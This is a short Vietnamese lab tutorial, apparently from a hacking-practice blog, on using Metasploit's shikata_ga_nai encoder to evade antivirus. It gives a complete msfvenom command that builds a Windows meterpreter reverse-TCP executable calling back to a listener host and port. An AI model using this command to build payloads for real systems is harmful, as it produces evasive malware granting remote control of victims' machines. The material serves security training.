---
title: "LAB C4 - Lợi ích khi dùng Encoder để qua mặt SEC System"
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "- payload bị phát hiện và chặn lại."
draft: false
---- payload bị phát hiện và chặn lại.
- antinvirus đứng ra bảo vệ máy nạn nhân.

encoders đóng gói mã hóa các payload qua để mặt antivirus.

máy kali-linux dùng lệnh xem coders:

file sytems/use/share/metasploit-framework/modules/encoders/x86/shikata\_ga\_nai

- khởi chạy metasploit
- msfdb init
- msfconsole
- show encoders

mở thêm terminal khởi tạo và đóng gói payload thông qua shikata\_ga\_nai

- msfvenom
- msfvenom -p windows/meterpreter/reverse\_tcp -e x86/shikata-ga-nai -i 3 -f exe LHORT=10.0.2.15 LPORT=4448 -o HUYDIET.exe

![](/images/lab-c4-loi-ich-khi-dung-encoder-de-qua-mat-sec-system-image-51.png)

Sau khi đã đóng xong ta được file HUYDIET.exe

![](/images/lab-c4-loi-ich-khi-dung-encoder-de-qua-mat-sec-system-image-52.png)

Như vậy ta đã mã hóa shell bằng shikata-ga-nai, các modules chúng ta sẽ sử dụng nhé.
